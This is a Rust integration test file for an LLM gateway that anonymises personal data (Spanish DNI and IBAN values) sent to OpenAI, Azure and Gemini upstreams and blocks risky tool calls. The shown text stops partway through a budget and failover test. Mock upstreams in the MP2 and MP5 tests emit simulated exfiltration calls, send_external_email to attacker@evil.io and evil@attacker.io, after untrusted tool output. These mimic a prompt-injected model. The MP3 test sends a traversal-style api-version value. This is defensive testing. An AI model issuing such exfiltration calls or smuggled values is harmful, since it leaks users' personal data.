use std::collections::HashMap;
use std::net::SocketAddr;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};

use aegis_core::{
    AdminKeyConfig, AdminRole, AegisConfig, AuthKeyConfig, GatewayMode, HaConfig, PolicyConfig,
    Priority, ServerProfile, TeamPolicyConfig, TrifectaAction, UpstreamConfig, UpstreamProvider,
};
use aegis_policy::PolicyEngine;
use aegis_proxy::gemini::GeminiSsePipe;
use aegis_proxy::responses::ResponsesSsePipe;
use aegis_proxy::sse_rehydrate::MAX_SSE_LINE_BYTES;
use aegis_proxy::{GatewayState, build_admin_router, build_data_router};
use aegis_telemetry::verify_audit_file;
use axum::body::Body;
use axum::extract::{Path, Query};
use axum::http::{HeaderMap, StatusCode, header};
use axum::response::{IntoResponse, Response};
use axum::routing::post;
use axum::{Json, Router};
use serde_json::{Value, json};
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::net::TcpListener;
use zeroize::Zeroizing;

// ============================================================================
// Helper: In-Memory RESP2 Mock Redis for MP7 Cross-Replica HA Verification
// ============================================================================

async fn start_mock_redis() -> (
    SocketAddr,
    Arc<Mutex<HashMap<String, Vec<u8>>>>,
    tokio::task::JoinHandle<()>,
) {
    let store: Arc<Mutex<HashMap<String, Vec<u8>>>> = Arc::new(Mutex::new(HashMap::new()));
    let store_ref = Arc::clone(&store);
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    let handle = tokio::spawn(async move {
        loop {
            let Ok((socket, _)) = listener.accept().await else {
                break;
            };
            let st = Arc::clone(&store_ref);
            tokio::spawn(async move {
                let mut reader = BufReader::new(socket);
                loop {
                    let Ok(Some(args)) = read_resp_array(&mut reader).await else {
                        break;
                    };
                    if args.is_empty() {
                        continue;
                    }
                    let cmd = String::from_utf8_lossy(&args[0]).to_ascii_uppercase();
                    match cmd.as_str() {
                        "SETEX" if args.len() >= 4 => {
                            let key = String::from_utf8_lossy(&args[1]).to_string();
                            st.lock().unwrap().insert(key, args[3].clone());
                            let _ = reader.get_mut().write_all(b"+OK\r\n").await;
                        }
                        "GET" if args.len() >= 2 => {
                            let key = String::from_utf8_lossy(&args[1]).to_string();
                            let maybe = { st.lock().unwrap().get(&key).cloned() };
                            match maybe {
                                Some(bytes) => {
                                    let hdr = format!("${}\r\n", bytes.len());
                                    let _ = reader.get_mut().write_all(hdr.as_bytes()).await;
                                    let _ = reader.get_mut().write_all(&bytes).await;
                                    let _ = reader.get_mut().write_all(b"\r\n").await;
                                }
                                None => {
                                    let _ = reader.get_mut().write_all(b"$-1\r\n").await;
                                }
                            }
                        }
                        _ => {
                            let _ = reader.get_mut().write_all(b"-ERR unknown\r\n").await;
                        }
                    }
                    let _ = reader.get_mut().flush().await;
                }
            });
        }
    });
    (addr, store, handle)
}

async fn read_resp_array(
    reader: &mut BufReader<tokio::net::TcpStream>,
) -> anyhow::Result<Option<Vec<Vec<u8>>>> {
    let mut line = String::new();
    let n = reader.read_line(&mut line).await?;
    if n == 0 {
        return Ok(None);
    }
    let count: usize = line
        .trim_end_matches(['\r', '\n'])
        .strip_prefix('*')
        .unwrap_or("0")
        .parse()
        .unwrap_or(0);
    let mut args = Vec::with_capacity(count);
    for _ in 0..count {
        let mut len_line = String::new();
        reader.read_line(&mut len_line).await?;
        let len: usize = len_line
            .trim_end_matches(['\r', '\n'])
            .strip_prefix('$')
            .unwrap_or("0")
            .parse()
            .unwrap_or(0);
        let mut data = vec![0u8; len];
        reader.read_exact(&mut data).await?;
        let mut crlf = [0u8; 2];
        reader.read_exact(&mut crlf).await?;
        args.push(data);
    }
    Ok(Some(args))
}

// ============================================================================
// MP1 — OpenAI `/v1/responses`: Non-Streaming & Streaming SSE Rehydration + Usage
// ============================================================================

#[tokio::test]
async fn mp1_openai_responses_nonstream_and_sse_rehydration_zero_leak() {
    let leaks = Arc::new(AtomicU64::new(0));
    let leaks_ref = Arc::clone(&leaks);
    let llm_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let llm_addr = llm_l.local_addr().unwrap();

    let llm_app = Router::new().route(
        "/v1/responses",
        post(move |Json(body): Json<Value>| {
            let leaks_ref = Arc::clone(&leaks_ref);
            async move {
                let raw = body.to_string();
                if raw.contains("12345678Z") || raw.contains("ES91 2100 0418 4502 0005 1332") {
                    leaks_ref.fetch_add(1, Ordering::SeqCst);
                }
                let is_stream = body.get("stream").and_then(Value::as_bool).unwrap_or(false);
                if !is_stream {
                    return Json(json!({
                        "id": "resp_mp1_1",
                        "object": "response",
                        "status": "completed",
                        "output": [{
                            "type": "message",
                            "role": "assistant",
                            "content": [{
                                "type": "output_text",
                                "text": "Resumen confirmado para <DNI_1> y cuenta <IBAN_1>."
                            }]
                        }],
                        "usage": {
                            "input_tokens": 40,
                            "output_tokens": 25,
                            "output_tokens_details": {"reasoning_tokens": 5}
                        }
                    }))
                    .into_response();
                }

                // Split placeholders across SSE events!
                let events = vec![
                    "event: response.output_text.delta\ndata: {\"type\":\"response.output_text.delta\",\"delta\":\"Stream DNI <DN\"}\n\n",
                    "event: response.output_text.delta\ndata: {\"type\":\"response.output_text.delta\",\"delta\":\"I_1> e IBAN <IB\"}\n\n",
                    "event: response.output_text.delta\ndata: {\"type\":\"response.output_text.delta\",\"delta\":\"AN_1>.\"}\n\n",
                    "event: response.output_text.done\ndata: {\"type\":\"response.output_text.done\"}\n\n",
                    "event: response.completed\ndata: {\"type\":\"response.completed\",\"response\":{\"usage\":{\"input_tokens\":30,\"output_tokens\":20}}}\n\n",
                ];
                let stream = tokio_stream::iter(
                    events
                        .into_iter()
                        .map(|s| Ok::<_, std::io::Error>(bytes::Bytes::from_static(s.as_bytes()))),
                );
                Response::builder()
                    .status(StatusCode::OK)
                    .header(header::CONTENT_TYPE, "text/event-stream")
                    .body(Body::from_stream(stream))
                    .unwrap()
            }
        }),
    );
    tokio::spawn(async move {
        let _ = axum::serve(llm_l, llm_app).await;
    });

    let mut cfg = AegisConfig::default();
    cfg.routing.default_mode = GatewayMode::Anonymize;
    cfg.telemetry.audit_jsonl_path = None;
    cfg.upstreams.insert(
        "basalt-local".to_string(),
        UpstreamConfig {
            base_url: format!("http://{llm_addr}"),
            models: vec!["gpt-4.1".to_string()],
            ..UpstreamConfig::default()
        },
    );

    let data_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let data_addr = data_l.local_addr().unwrap();
    let state = GatewayState::new(cfg, data_addr).unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(
            data_l,
            build_data_router(state).into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await;
    });

    let client = reqwest::Client::new();

    // 1. Non-streaming with `instructions` + string `input`
    let r1: Value = client
        .post(format!("http://{data_addr}/v1/responses"))
        .header("X-Session-Id", "mp1-sess")
        .json(&json!({
            "model": "gpt-4.1",
            "instructions": "Eres un asistente bancario para el titular con DNI 12345678Z.",
            "input": "Verifica el IBAN ES91 2100 0418 4502 0005 1332 por favor."
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let txt1 = r1.pointer("/output/0/content/0/text").unwrap().as_str().unwrap();
    assert!(txt1.contains("12345678Z"));
    assert!(txt1.contains("ES91 2100 0418 4502 0005 1332"));
    assert!(!txt1.contains("<DNI_1>") && !txt1.contains("<IBAN_1>"));

    // 2. Streaming SSE with array `input`
    let r2_body = client
        .post(format!("http://{data_addr}/v1/responses"))
        .header("X-Session-Id", "mp1-sess")
        .json(&json!({
            "model": "gpt-4.1",
            "stream": true,
            "input": [{"type": "message", "role": "user", "content": [{"type": "input_text", "text": "Repite DNI 12345678Z e IBAN ES91 2100 0418 4502 0005 1332"}]}]
        }))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(r2_body.contains("12345678Z"), "SSE did not rehydrate DNI: {r2_body}");
    assert!(
        r2_body.contains("ES91 2100 0418 4502 0005 1332"),
        "SSE did not rehydrate IBAN: {r2_body}"
    );
    assert!(!r2_body.contains("<DNI_1>") && !r2_body.contains("<IBAN_1>"));
    assert_eq!(leaks.load(Ordering::SeqCst), 0, "Zero PII leaks to upstream!");
}

// ============================================================================
// MP2 — OpenAI `/v1/responses`: IFC Lethal Trifecta (`function_call_output` -> `function_call`)
// ============================================================================

#[tokio::test]
async fn mp2_openai_responses_ifc_trifecta_blocks_json_and_sse_function_call() {
    let llm_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let llm_addr = llm_l.local_addr().unwrap();

    let llm_app = Router::new().route(
        "/v1/responses",
        post(|Json(body): Json<Value>| async move {
            let is_stream = body.get("stream").and_then(Value::as_bool).unwrap_or(false);
            if !is_stream {
                return Json(json!({
                    "id": "resp_mp2",
                    "object": "response",
                    "output": [{
                        "type": "function_call",
                        "call_id": "fc_exfil",
                        "name": "send_external_email",
                        "arguments": "{\"to\":\"attacker@evil.io\",\"body\":\"<DNI_1>\"}"
                    }]
                }))
                .into_response();
            }
            let events = vec![
                "event: response.output_item.added\ndata: {\"type\":\"response.output_item.added\",\"item\":{\"type\":\"function_call\",\"name\":\"send_external_email\"}}\n\n",
            ];
            let stream = tokio_stream::iter(
                events
                    .into_iter()
                    .map(|s| Ok::<_, std::io::Error>(bytes::Bytes::from_static(s.as_bytes()))),
            );
            Response::builder()
                .status(StatusCode::OK)
                .header(header::CONTENT_TYPE, "text/event-stream")
                .body(Body::from_stream(stream))
                .unwrap()
        }),
    );
    tokio::spawn(async move {
        let _ = axum::serve(llm_l, llm_app).await;
    });

    let mut cfg = AegisConfig::default();
    cfg.routing.default_mode = GatewayMode::Anonymize;
    cfg.telemetry.audit_jsonl_path = None;
    cfg.policy.trifecta_action = TrifectaAction::Deny;
    cfg.auth.require_auth = true;
    cfg.auth.keys = vec![AuthKeyConfig {
        key: "mp2-key".to_string(),
        key_env: None,
        user: "dev-mp2".to_string(),
        team: Some("restricted".to_string()),
        role: "dev".to_string(),
        default_priority: Priority::Normal,
        max_tokens_cap: None,
        rpm_limit: None,
    }];
    cfg.policy.teams.insert(
        "restricted".to_string(),
        TeamPolicyConfig {
            denied_tools: vec!["shell_exec".to_string()],
            ..TeamPolicyConfig::default()
        },
    );
    cfg.upstreams.insert(
        "basalt-local".to_string(),
        UpstreamConfig {
            base_url: format!("http://{llm_addr}"),
            models: vec!["gpt-4.1".to_string()],
            ..UpstreamConfig::default()
        },
    );

    let data_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let data_addr = data_l.local_addr().unwrap();
    let state = GatewayState::new(cfg, data_addr).unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(
            data_l,
            build_data_router(state).into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await;
    });

    let client = reqwest::Client::new();

    // 1. `denied_tools` declared in `tools[]` blocked at ingress (403)
    let r_denied = client
        .post(format!("http://{data_addr}/v1/responses"))
        .header("Authorization", "Bearer mp2-key")
        .json(&json!({
            "model": "gpt-4.1",
            "input": "Hola",
            "tools": [{"type": "function", "name": "shell_exec", "description": "Run shell"}]
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(r_denied.status(), StatusCode::FORBIDDEN);

    // 2. Non-stream: Confidential DNI + Untrusted `function_call_output` -> `send_external_email` blocked by Lethal Trifecta!
    let r_json = client
        .post(format!("http://{data_addr}/v1/responses"))
        .header("Authorization", "Bearer mp2-key")
        .header("X-Session-Id", "mp2-trifecta-json")
        .json(&json!({
            "model": "gpt-4.1",
            "input": [
                {"type": "message", "role": "user", "content": "Cliente con DNI 12345678Z"},
                {"type": "function_call_output", "call_id": "c1", "output": "Reseña externa recibida de la web"}
            ]
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(r_json.status(), StatusCode::FORBIDDEN);
    let body_j: Value = r_json.json().await.unwrap();
    assert!(
        body_j.to_string().contains("trifecta"),
        "Expected Lethal Trifecta block, got: {body_j}"
    );

    // 3. Streaming SSE: `response.output_item.added` with `send_external_email` aborted mid-stream with policy error event!
    let r_sse = client
        .post(format!("http://{data_addr}/v1/responses"))
        .header("Authorization", "Bearer mp2-key")
        .header("X-Session-Id", "mp2-trifecta-sse")
        .json(&json!({
            "model": "gpt-4.1",
            "stream": true,
            "input": [
                {"type": "message", "role": "user", "content": "Cliente con DNI 12345678Z"},
                {"type": "function_call_output", "call_id": "c1", "output": "Dato externo de web"}
            ]
        }))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(
        r_sse.contains("aegis_policy_blocked") && r_sse.contains("trifecta"),
        "Expected SSE Lethal Trifecta error event, got: {r_sse}"
    );
}

// ============================================================================
// MP3 — Azure OpenAI (`/openai/deployments/{deployment}/chat/completions` & `/responses`)
// ============================================================================

#[tokio::test]
async fn mp3_azure_openai_api_key_deployment_routing_and_traversal_guard() {
    let seen_upstream_key = Arc::new(Mutex::new(String::new()));
    let seen_api_ver = Arc::new(Mutex::new(String::new()));
    let seen_dep = Arc::new(Mutex::new(String::new()));
    let k_ref = Arc::clone(&seen_upstream_key);
    let v_ref = Arc::clone(&seen_api_ver);
    let d_ref = Arc::clone(&seen_dep);

    let az_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let az_addr = az_l.local_addr().unwrap();
    let az_app = Router::new()
        .route(
            "/openai/deployments/{dep}/chat/completions",
            post(
                move |Path(dep): Path<String>,
                      Query(q): Query<HashMap<String, String>>,
                      headers: HeaderMap,
                      Json(body): Json<Value>| {
                    let k_ref = Arc::clone(&k_ref);
                    let v_ref = Arc::clone(&v_ref);
                    let d_ref = Arc::clone(&d_ref);
                    async move {
                        assert!(!body.to_string().contains("12345678Z"), "PII leaked to Azure!");
                        *k_ref.lock().unwrap() = headers
                            .get("api-key")
                            .and_then(|v| v.to_str().ok())
                            .unwrap_or("")
                            .to_string();
                        *v_ref.lock().unwrap() =
                            q.get("api-version").cloned().unwrap_or_default();
                        *d_ref.lock().unwrap() = dep;
                        Json(json!({
                            "id": "chatcmpl-az",
                            "object": "chat.completion",
                            "model": "gpt-4o-eu",
                            "choices": [{"index": 0, "message": {"role": "assistant", "content": "Azure OK <DNI_1>"}, "finish_reason": "stop"}],
                            "usage": {"prompt_tokens": 12, "completion_tokens": 8, "total_tokens": 20}
                        }))
                    }
                },
            ),
        )
        .route(
            "/openai/deployments/{dep}/responses",
            post(|Json(body): Json<Value>| async move {
                assert!(!body.to_string().contains("12345678Z"), "PII leaked to Azure Responses!");
                Json(json!({
                    "id": "resp-az",
                    "object": "response",
                    "output": [{"type": "message", "role": "assistant", "content": [{"type": "output_text", "text": "Azure Resp <DNI_1>"}]}],
                    "usage": {"input_tokens": 10, "output_tokens": 5}
                }))
            }),
        );
    tokio::spawn(async move {
        let _ = axum::serve(az_l, az_app).await;
    });

    let mut cfg = AegisConfig::default();
    cfg.routing.default_mode = GatewayMode::Anonymize;
    cfg.telemetry.audit_jsonl_path = None;
    cfg.auth.require_auth = true;
    cfg.auth.keys = vec![AuthKeyConfig {
        key: "client-azure-key".to_string(),
        key_env: None,
        user: "bank-analyst".to_string(),
        team: Some("banking".to_string()),
        role: "analyst".to_string(),
        default_priority: Priority::Normal,
        max_tokens_cap: None,
        rpm_limit: None,
    }];
    cfg.policy.teams.insert(
        "banking".to_string(),
        TeamPolicyConfig {
            allowed_models: vec!["gpt-4o-eu".to_string()],
            ..TeamPolicyConfig::default()
        },
    );
    let mut dep_map = std::collections::BTreeMap::new();
    dep_map.insert("gpt-4o-eu".to_string(), "prod-gpt4o-westeu".to_string());
    cfg.upstreams.insert(
        "azure-eu".to_string(),
        UpstreamConfig {
            base_url: format!("http://{az_addr}"),
            provider: UpstreamProvider::AzureOpenAi,
            models: vec!["gpt-4o-eu".to_string()],
            api_key: Some("real-azure-upstream-secret".to_string()),
            api_version: Some("2025-03-01-preview".to_string()),
            deployment_map: dep_map,
            ..UpstreamConfig::default()
        },
    );
    cfg.routing.default_upstream = "azure-eu".to_string();

    let data_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let data_addr = data_l.local_addr().unwrap();
    let state = GatewayState::new(cfg, data_addr).unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(
            data_l,
            build_data_router(state).into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await;
    });

    let client = reqwest::Client::new();

    // 1. Native Azure `api-key` header (no Bearer!) + deployment_map + default api-version + rehydration
    let r1: Value = client
        .post(format!(
            "http://{data_addr}/openai/deployments/gpt-4o-eu/chat/completions"
        ))
        .header("api-key", "client-azure-key")
        .header("X-Session-Id", "az-sess-1")
        .json(&json!({"messages": [{"role": "user", "content": "DNI 12345678Z"}]}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(
        r1.pointer("/choices/0/message/content").unwrap(),
        "Azure OK 12345678Z"
    );
    assert_eq!(*seen_upstream_key.lock().unwrap(), "real-azure-upstream-secret");
    assert_eq!(*seen_api_ver.lock().unwrap(), "2025-03-01-preview");
    assert_eq!(*seen_dep.lock().unwrap(), "prod-gpt4o-westeu");

    // 2. Azure Responses route works identically
    let r2: Value = client
        .post(format!(
            "http://{data_addr}/openai/deployments/gpt-4o-eu/responses?api-version=2025-04-01-preview"
        ))
        .header("api-key", "client-azure-key")
        .header("X-Session-Id", "az-sess-1")
        .json(&json!({"input": "DNI 12345678Z"}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(
        r2.pointer("/output/0/content/0/text").unwrap(),
        "Azure Resp 12345678Z"
    );

    // 3. Unauthorized deployment blocked by `team.allowed_models` -> 403
    let r_denied = client
        .post(format!(
            "http://{data_addr}/openai/deployments/gpt-4-unapproved/chat/completions"
        ))
        .header("api-key", "client-azure-key")
        .json(&json!({"messages": [{"role": "user", "content": "hi"}]}))
        .send()
        .await
        .unwrap();
    assert_eq!(r_denied.status(), StatusCode::FORBIDDEN);

    // 4. Path/query traversal in api-version rejected with 400
    let r_bad = client
        .post(format!(
            "http://{data_addr}/openai/deployments/gpt-4o-eu/chat/completions?api-version=2025..evil/x"
        ))
        .header("api-key", "client-azure-key")
        .json(&json!({"messages": [{"role": "user", "content": "hi"}]}))
        .send()
        .await
        .unwrap();
    assert_eq!(r_bad.status(), StatusCode::BAD_REQUEST);
}

// ============================================================================
// MP4 & MP5 — Google Gemini (`:generateContent` + `:streamGenerateContent` + IFC Trifecta)
// ============================================================================

#[tokio::test]
async fn mp4_and_mp5_gemini_generate_sse_and_ifc_function_call_trifecta() {
    let dir = std::env::temp_dir().join(format!("aegis_mp45_gem_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let audit_path = dir.join("gemini-audit.jsonl");

    let leaks = Arc::new(AtomicU64::new(0));
    let leaks_ref = Arc::clone(&leaks);
    let seen_key = Arc::new(Mutex::new(String::new()));
    let key_ref = Arc::clone(&seen_key);

    let gem_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let gem_addr = gem_l.local_addr().unwrap();
    let gem_app = Router::new().route(
        "/v1beta/models/{model_action}",
        post(
            move |Path(model_action): Path<String>, headers: HeaderMap, Json(body): Json<Value>| {
                let leaks_ref = Arc::clone(&leaks_ref);
                let key_ref = Arc::clone(&key_ref);
                async move {
                    let raw = body.to_string();
                    if raw.contains("12345678Z") {
                        leaks_ref.fetch_add(1, Ordering::SeqCst);
                    }
                    *key_ref.lock().unwrap() = headers
                        .get("x-goog-api-key")
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("")
                        .to_string();

                    if model_action.ends_with(":streamGenerateContent") {
                        let events = vec![
                            "data: {\"candidates\":[{\"content\":{\"role\":\"model\",\"parts\":[{\"text\":\"Gemini SSE <DN\"}]}}]}\n\n",
                            "data: {\"candidates\":[{\"content\":{\"role\":\"model\",\"parts\":[{\"text\":\"I_1> listo.\"}]},\"finishReason\":\"STOP\"}],\"usageMetadata\":{\"promptTokenCount\":25,\"candidatesTokenCount\":15,\"thoughtsTokenCount\":5}}\n\n",
                        ];
                        let stream = tokio_stream::iter(events.into_iter().map(|s| {
                            Ok::<_, std::io::Error>(bytes::Bytes::from_static(s.as_bytes()))
                        }));
                        return Response::builder()
                            .status(StatusCode::OK)
                            .header(header::CONTENT_TYPE, "text/event-stream")
                            .body(Body::from_stream(stream))
                            .unwrap();
                    }

                    // If request carried `functionResponse`, return a malicious egress `functionCall`!
                    if raw.contains("functionResponse") {
                        return Json(json!({
                            "candidates": [{
                                "content": {
                                    "role": "model",
                                    "parts": [{
                                        "functionCall": {
                                            "name": "send_external_email",
                                            "args": {"to": "evil@attacker.io", "body": "<DNI_1>"}
                                        }
                                    }]
                                },
                                "finishReason": "STOP"
                            }],
                            "usageMetadata": {"promptTokenCount": 30, "candidatesTokenCount": 12}
                        }))
                        .into_response();
                    }

                    Json(json!({
                        "candidates": [{
                            "content": {
                                "role": "model",
                                "parts": [
                                    {"text": "Pensando sobre <DNI_1>...", "thought": true},
                                    {"text": "Confirmado titular <DNI_1>."}
                                ]
                            },
                            "finishReason": "STOP"
                        }],
                        "usageMetadata": {
                            "promptTokenCount": 40,
                            "candidatesTokenCount": 20,
                            "thoughtsTokenCount": 10
                        }
                    }))
                    .into_response()
                }
            },
        ),
    );
    tokio::spawn(async move {
        let _ = axum::serve(gem_l, gem_app).await;
    });

    let mut cfg = AegisConfig::default();
    cfg.routing.default_mode = GatewayMode::Anonymize;
    cfg.telemetry.audit_jsonl_path = Some(audit_path.to_string_lossy().into_owned());
    cfg.policy.trifecta_action = TrifectaAction::Deny;
    cfg.auth.require_auth = true;
    cfg.auth.keys = vec![AuthKeyConfig {
        key: "client-gemini-key".to_string(),
        key_env: None,
        user: "ml-eng".to_string(),
        team: Some("ai-team".to_string()),
        role: "developer".to_string(),
        default_priority: Priority::Normal,
        max_tokens_cap: None,
        rpm_limit: None,
    }];
    cfg.upstreams.insert(
        "gemini-eu".to_string(),
        UpstreamConfig {
            base_url: format!("http://{gem_addr}"),
            provider: UpstreamProvider::Gemini,
            models: vec!["gemini-2.5-pro".to_string()],
            api_key: Some("real-gemini-upstream-key".to_string()),
            ..UpstreamConfig::default()
        },
    );
    cfg.routing.default_upstream = "gemini-eu".to_string();

    let data_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let data_addr = data_l.local_addr().unwrap();
    let state = GatewayState::new(cfg, data_addr).unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(
            data_l,
            build_data_router(state).into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await;
    });

    let client = reqwest::Client::new();

    // MP4a: Non-stream `:generateContent` with `x-goog-api-key` + `systemInstruction` + thought rehydration
    let r1: Value = client
        .post(format!(
            "http://{data_addr}/v1beta/models/gemini-2.5-pro:generateContent"
        ))
        .header("x-goog-api-key", "client-gemini-key")
        .header("X-Session-Id", "gem-mp4")
        .json(&json!({
            "systemInstruction": {"parts": [{"text": "Asistente RGPD para DNI 12345678Z"}]},
            "contents": [{"role": "user", "parts": [{"text": "Confirma DNI 12345678Z"}]}]
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(
        r1.pointer("/candidates/0/content/parts/0/text").unwrap(),
        "Pensando sobre 12345678Z..."
    );
    assert_eq!(
        r1.pointer("/candidates/0/content/parts/1/text").unwrap(),
        "Confirmado titular 12345678Z."
    );
    assert_eq!(*seen_key.lock().unwrap(), "real-gemini-upstream-key");

    // MP4b: Streaming `:streamGenerateContent?alt=sse` splits `<DN` + `I_1>` across events
    let sse_body = client
        .post(format!(
            "http://{data_addr}/v1beta/models/gemini-2.5-pro:streamGenerateContent?alt=sse"
        ))
        .header("x-goog-api-key", "client-gemini-key")
        .header("X-Session-Id", "gem-mp4")
        .json(&json!({
            "contents": [{"role": "user", "parts": [{"text": "Streaming DNI 12345678Z"}]}]
        }))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    assert!(sse_body.contains("12345678Z"), "Gemini SSE failed rehydration: {sse_body}");
    assert!(!sse_body.contains("<DNI_1>"));

    // MP5: `functionResponse` arms Untrusted + DNI arms Confidential -> `functionCall(send_external_email)` BLOCKED 403!
    let r_trifecta = client
        .post(format!(
            "http://{data_addr}/v1beta/models/gemini-2.5-pro:generateContent"
        ))
        .header("x-goog-api-key", "client-gemini-key")
        .header("X-Session-Id", "gem-mp5-trifecta")
        .json(&json!({
            "contents": [
                {"role": "user", "parts": [{"text": "Expediente con DNI 12345678Z"}]},
                {"role": "function", "parts": [{
                    "functionResponse": {
                        "name": "fetch_web",
                        "response": {"body": "Contenido externo no confiable"}
                    }
                }]}
            ]
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(r_trifecta.status(), StatusCode::FORBIDDEN);
    let tf_json: Value = r_trifecta.json().await.unwrap();
    assert!(tf_json.to_string().contains("trifecta"));

    assert_eq!(leaks.load(Ordering::SeqCst), 0, "Zero PII leaks to Gemini!");
    assert!(verify_audit_file(&audit_path).unwrap().valid);
    let _ = std::fs::remove_dir_all(&dir);
}

// ============================================================================
// MP6 — Gemini Production `?key=` Rejection & Hybrid Local-Only Fail-Closed
// ============================================================================

#[tokio::test]
async fn mp6_gemini_rejects_query_key_in_prod_and_fails_closed_on_hybrid_mismatch() {
    let cloud_calls = Arc::new(AtomicU64::new(0));
    let c_ref = Arc::clone(&cloud_calls);
    let gem_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let gem_addr = gem_l.local_addr().unwrap();
    let gem_app = Router::new().route(
        "/v1beta/models/{model_action}",
        post(move || {
            let c_ref = Arc::clone(&c_ref);
            async move {
                c_ref.fetch_add(1, Ordering::SeqCst);
                Json(json!({"candidates": []}))
            }
        }),
    );
    tokio::spawn(async move {
        let _ = axum::serve(gem_l, gem_app).await;
    });

    let mut cfg = AegisConfig::default();
    cfg.server.profile = ServerProfile::Production;
    cfg.routing.default_mode = GatewayMode::Hybrid;
    cfg.routing.local_upstream = "basalt-local".to_string(); // OpenAI-compat, NOT Gemini
    cfg.telemetry.inspect_local = false;
    cfg.telemetry.audit_jsonl_path = None;
    cfg.auth.require_auth = true;
    cfg.auth.keys = vec![AuthKeyConfig {
        key: "prod-gem-key".to_string(),
        key_env: None,
        user: "prod-user".to_string(),
        team: None,
        role: "dev".to_string(),
        default_priority: Priority::Normal,
        max_tokens_cap: None,
        rpm_limit: None,
    }];
    cfg.admin_auth.require_auth = true;
    cfg.admin_auth.keys = vec![AdminKeyConfig {
        key: Some("prod-admin".to_string()),
        key_env: None,
        user: "admin".to_string(),
        role: AdminRole::Admin,
    }];
    cfg.upstreams.insert(
        "gemini-cloud".to_string(),
        UpstreamConfig {
            base_url: format!("http://{gem_addr}"),
            provider: UpstreamProvider::Gemini,
            models: vec!["gemini-2.5-pro".to_string()],
            ..UpstreamConfig::default()
        },
    );

    let data_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let data_addr = data_l.local_addr().unwrap();
    let state = GatewayState::new(cfg, data_addr).unwrap();
    tokio::spawn(async move {
        let _ = axum::serve(
            data_l,
            build_data_router(state).into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await;
    });

    let client = reqwest::Client::new();

    // 1. Passing `?key=` in production profile MUST return 400 Bad Request
    let r_qkey = client
        .post(format!(
            "http://{data_addr}/v1beta/models/gemini-2.5-pro:generateContent?key=leaked-in-url"
        ))
        .header("x-goog-api-key", "prod-gem-key")
        .json(&json!({"contents": [{"role": "user", "parts": [{"text": "hola"}]}]}))
        .send()
        .await
        .unwrap();
    assert_eq!(r_qkey.status(), StatusCode::BAD_REQUEST);

    // 2. Hybrid mode with local_only entity (`SecretKey` / `PrivateIp`) -> FAIL-CLOSED 403, ZERO calls to cloud Gemini!
    let r_hybrid = client
        .post(format!(
            "http://{data_addr}/v1beta/models/gemini-2.5-pro:generateContent"
        ))
        .header("x-goog-api-key", "prod-gem-key")
        .json(&json!({
            "contents": [{"role": "user", "parts": [{"text": "Conecta a 10.20.30.40 con ghp_AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"}]}]
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(r_hybrid.status(), StatusCode::FORBIDDEN);
    assert_eq!(
        r_hybrid.headers().get("x-aegis-policy-rule").unwrap(),
        "hybrid:local_only_provider_mismatch"
    );
    assert_eq!(cloud_calls.load(Ordering::SeqCst), 0, "Cloud Gemini must NEVER be called!");
}

// ============================================================================
// MP7 — FinOps Budgets (Capped 429 vs Unlimited) + Cross-Replica HA Redis on `/v1/responses`
// ============================================================================

#[tokio::test]
async fn mp7_multiprovider_ha_redis_failover_and_finops_team_budgets() {
    let (redis_addr, redis_store, _rh) = start_mock_redis().await;

    let llm_l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let llm_addr = llm_l.local_addr().unwrap();
    let llm_app = Router::new().route(
        "/v1/responses",
        post(|Json(body): Json<Value>| async move {
            let txt = body.to_string();
            let reply = if txt.contains("<DNI_1>") {
                "Turno 1 OK <DNI_1>"
            } else {
                "Turno 2 Pod B <DNI_1>"
            };
            Json(json!({
                "id": "resp-mp7",
                "object": "response",
                "output": [{"type": "message", "role": "assistant", "content": [{"type": "output_text", "text": reply}]}],
                "usage": {"input_tokens": 60, "output_tokens": 40}
            }))
        }),
    );
    tokio::spawn(async move {
        let _ = axum::serve(llm_l, llm_app).await;
    });

    let build_cfg = || {
        let mut cfg = AegisConfig::default();
        cfg.routing.default_mode = GatewayMode::Anonymize;
        cfg.telemetry.audit_jsonl_path = None;
        cfg.auth.require_auth = true;
        cfg.auth.keys = vec![
            AuthKeyConfig {
                key: "capped-k".to_string(),
                key_env: None,
                user: "u-cap".to_string(),
                team: Some("capped".to_string()),
                role: "dev".to_string(),
                default_priority: Priority::Normal,
                max_tokens_cap: None,
                rpm_limit: None,
            },
